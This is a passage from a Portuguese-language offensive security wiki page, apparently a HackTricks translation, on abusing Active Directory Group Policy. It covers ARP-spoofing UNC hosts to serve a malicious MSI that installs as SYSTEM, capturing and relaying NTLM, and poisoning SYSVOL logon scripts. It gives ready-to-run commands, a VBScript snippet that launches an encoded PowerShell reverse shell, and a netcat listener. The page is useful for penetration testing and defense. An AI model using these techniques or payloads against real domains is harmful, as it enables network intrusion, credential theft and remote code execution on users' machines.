Se a GPO vinculada implantar um MSI de um caminho UNC, o cliente o buscará durante a **inicialização do computador** e o instalará como **`NT AUTHORITY\SYSTEM`**. Ao falsificar o host referenciado e disponibilizar um MSI malicioso no **mesmo compartilhamento/caminho/nome**, você pode transformar `WriteGPLink` em execução de código como SYSTEM **sem modificar o SYSVOL**.

Restrições importantes:

- **O tempo é importante**: o novo vínculo é detectado na atualização da política (normalmente a cada ~90 minutos), mas **Instalação de Software** geralmente é acionada na **reinicialização**.
- O Windows Installer geralmente rastreia a implantação usando o **`ProductCode`** do pacote. Se o produto já estiver instalado, a implantação poderá ser ignorada.
- Para evitar que o instalador rejeite o pacote, corrija o MSI malicioso para que seu **`ProductCode`** e **`PackageCode`** correspondam aos do pacote legítimo esperado pela GPO.
- Arquivos de anúncio `.aas` antigos podem permanecer no `SYSVOL`; portanto, valide se a implantação ainda parece ativa antes de depender dela.

```bash
ip addr add <unc_host_ip>/32 dev <iface>
arpspoof-ng -i <iface> -t <victim1>,<victim2> -s <unc_host_ip>
smbserver.py <share> ./payloads -smb2support --interface-address <unc_host_ip> -debug -ts
```

#### <span class="translation-source-anchor" id="drive-map-unc-hijack---ntlm-capture--webdav-relay"></span>Sequestro de UNC de mapeamento de unidade -> captura de NTLM / relay de WebDAV

Os mapeamentos de unidade GPP em `Drives.xml` fazem com que os usuários se autentiquem no caminho UNC configurado durante o logon ou a reconexão. Se você falsificar o host referenciado, poderá capturar **NetNTLMv2**. Se o SMB for deliberadamente levado a falhar, o Windows poderá tentar novamente por **WebDAV**, enviando **NTLM por HTTP**, que é muito mais flexível para retransmissões para **LDAP(S)**, **AD CS** ou **SMB**.

#### <span class="translation-source-anchor" id="logonstartup-script-unc-hijack"></span>Sequestro de script de logon/inicialização UNC

O mesmo padrão se aplica a scripts hospedados em UNC encontrados em `SYSVOL`:

- **Scripts de logon** geralmente são executados no contexto do **usuário** .
- **Scripts de inicialização** geralmente são executados no contexto de **computador / SYSTEM** .

Se o caminho do script apontar para um nome de host que possa ser falsificado, redirecione o host UNC e forneça conteúdo de script substituto no local esperado.

## <span class="translation-source-anchor" id="sysvolnetlogon-logon-script-poisoning"></span>Envenenamento de scripts de logon no SYSVOL/NETLOGON

Caminhos graváveis em `\\<dc>\SYSVOL\<domain>\scripts\` ou `\\<dc>\NETLOGON\` permitem adulterar scripts de logon executados quando o usuário inicia sessão via GPO. Isso permite a execução de código no contexto de segurança dos usuários que iniciam sessão.

### <span class="translation-source-anchor" id="locate-logon-scripts"></span>Localizar scripts de logon
- Inspecione os atributos do usuário para encontrar um script de logon configurado:

```powershell
Get-DomainUser -Identity <user> -Properties scriptPath, scriptpath
```

- Rastreie os compartilhamentos do domínio para encontrar atalhos ou referências a scripts:

```bash
# NetExec spider (authenticated)
netexec smb <dc_fqdn> -u <user> -p <pass> -M spider_plus
```

- Analise arquivos `.lnk` para resolver destinos que apontem para SYSVOL/NETLOGON (truque útil para DFIR e para atacantes sem acesso direto à GPO):

```bash
# LnkParse3
lnkparse login.vbs.lnk
# Example target revealed:
# C:\Windows\SYSVOL\sysvol\<domain>\scripts\login.vbs
```

- O BloodHound exibe o atributo de script de logon `scriptPath` do objeto de usuário, quando presente. Scripts de logon configurados por GPO são uma referência de política separada; portanto, inspecione também a GPO aplicável.

### <span class="translation-source-anchor" id="validate-write-access-dont-trust-share-listings"></span>Valide o acesso de gravação (não confie nas listagens de compartilhamentos)
Ferramentas automatizadas podem mostrar SYSVOL/NETLOGON como somente leitura, mesmo quando o arquivo específico tem uma ACL NTFS diferente. Comece com uma inspeção somente leitura do arquivo e do diretório pai; ACEs Allow correspondentes continuam sendo candidatas, pois o acesso efetivo por SMB e NTFS, as ACEs Deny e o token atual são fatores relevantes:

```powershell
Get-Acl -LiteralPath '\\dc.example.test\SYSVOL\example.test\scripts\login.vbs' |
  Format-List Owner,AccessToString
Get-Acl -LiteralPath '\\dc.example.test\SYSVOL\example.test\scripts' |
  Format-List Owner,AccessToString
```

Um teste de gravação autorizado deve ser específico ao alvo e reversível, com backup e restauração do script original. Não sobrescreva um script de logon funcional apenas para testar o acesso; uma gravação bem-sucedida pode executar na próxima vez que um usuário iniciar sessão.

### <span class="translation-source-anchor" id="poison-a-vbscript-logon-script-for-rce"></span>Envenenar um script de logon VBScript para RCE
Acrescente um comando que inicie um shell reverso do PowerShell (gere-o em revshells.com) e mantenha a lógica original para evitar interromper as funções de negócio:

```vb
' At top of login.vbs
Set cmdshell = CreateObject("Wscript.Shell")
cmdshell.run "powershell -e <BASE64_PAYLOAD>"

' Existing mappings remain
MapNetworkShare "\\\\<dc_fqdn>\\apps", "V"
MapNetworkShare "\\\\<dc_fqdn>\\docs", "L"
```

Escute no seu host e aguarde o próximo logon interativo:

```bash
rlwrap -cAr nc -lnvp 443
```

Notes:
- A execução ocorre com o token do usuário que iniciou sessão (não SYSTEM). O escopo é o vínculo da GPO (OU, site, domínio) que aplica esse script.
- Após o uso, faça a limpeza restaurando o conteúdo e os carimbos de data/hora originais.


## <span class="translation-source-anchor" id="references"></span>Referências

- [1] [Exploração de ACLs/ACEs do Active Directory](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/abusing-active-directory-acls-aces)
- [2] [Contas privilegiadas e privilégios de token](https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse/privileged-accounts-and-token-privileges)
- [3] [BloodHound 1.3 – A atualização dos caminhos de ataque de ACL](https://wald0.com/?p=112)
- [4] [Enumeração de ActiveDirectoryRights - Microsoft Learn](https://learn.microsoft.com/en-us/dotnet/api/system.directoryservices.activedirectoryrights?view=netframework-4.7.2)
- [5] [Escalonamento de privilégios com ACLs no Active Directory](https://blog.fox-it.com/2018/04/26/escalating-privileges-with-acls-in-active-directory/)
- [6] [Verificação de privilégios e contas privilegiadas do Active Directory](https://adsecurity.org/?p=3658)
- [7] [Construtor ActiveDirectoryAccessRule - Microsoft Learn](https://learn.microsoft.com/en-us/dotnet/api/system.directoryservices.activedirectoryaccessrule.-ctor?view=netframework-4.7.2#System_DirectoryServices_ActiveDirectoryAccessRule__ctor_System_Security_Principal_IdentityReference_System_DirectoryServices_ActiveDirectoryRights_System_Security_AccessControl_AccessControlType_)
- [8] [BloodyAD – operações de atributos/UAC do AD no Linux](https://github.com/CravateRouge/bloodyAD)
- [9] [Samba – net rpc (associação a grupos)](https://www.samba.org/)
- [10] [HTB Puppy: abuso de ACLs do AD, quebra de Argon2 do KeePassXC e descriptografia de DPAPI até administrador do DC](https://0xdf.gitlab.io/2025/09/27/htb-puppy.html)
- [11] [TrustedSec - ARP Around and Find Out: sequestro de caminhos UNC de GPO para execução de código e retransmissão NTLM](https://trustedsec.com/blog/arp-around-and-find-out-hijacking-gpo-unc-paths-for-code-execution-and-ntlm-relay)
- [12] [GPOddity: explorando GPOs do Active Directory por meio de retransmissão NTLM e muito mais](https://www.synacktiv.com/publications/gpoddity-exploiting-active-directory-gpos-through-ntlm-relaying-and-more)
- [13] [OU dando risada? - Petros Koutroumpis](https://labs.withsecure.com/publications/ou-having-a-laugh)
- [14] [OUned.py: explorando vetores de ataque de ACL em unidades organizacionais ocultas no Active Directory](https://www.synacktiv.com/publications/ounedpy-exploiting-hidden-organizational-units-acl-attack-vectors-in-active-directory)
- [15] [Simulação de serviços legítimos do Active Directory na rede: o caso da exploração de GPO](https://synacktiv.com/en/publications/simulating-legitimate-active-directory-services-on-the-network-the-case-of-gpo.html)
- [16] [Synacktiv GPOddity](https://github.com/synacktiv/GPOddity)
- [17] [Synacktiv OUned](https://github.com/synacktiv/OUned)
- [18] [HTB: Hercules — movimentação entre OUs e abuso de ACLs herdadas](https://0xdf.gitlab.io/2026/09/21/htb-hercules.html)
- [19] [Filtro SID como limite de segurança entre domínios? (Parte 4) - Ataque a GPO no site](https://itm8.com/articles/sid-filter-as-security-boundary-between-domains-part-4)
- [20] [Site à vista: enumeração e ataques a sites do Active Directory](https://www.synacktiv.com/en/publications/site-unseen-enumerating-and-attacking-active-directory-sites)
- [21] [New-GPLink - Microsoft Learn](https://learn.microsoft.com/en-us/powershell/module/grouppolicy/new-gplink?view=windowsserver2025-ps)
- [22] [GroupPolicyBackdoor](https://github.com/synacktiv/GroupPolicyBackdoor)
- [23] [Get-ADDomainController - Microsoft Learn](https://learn.microsoft.com/en-us/powershell/module/activedirectory/get-addomaincontroller?view=windowsserver2025-ps)
- [24] [Escopo da Política de Grupo no Windows - Microsoft Learn](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/manage/group-policy/group-policy-scope)
{{#include ../../../banners/hacktricks-training.md}}
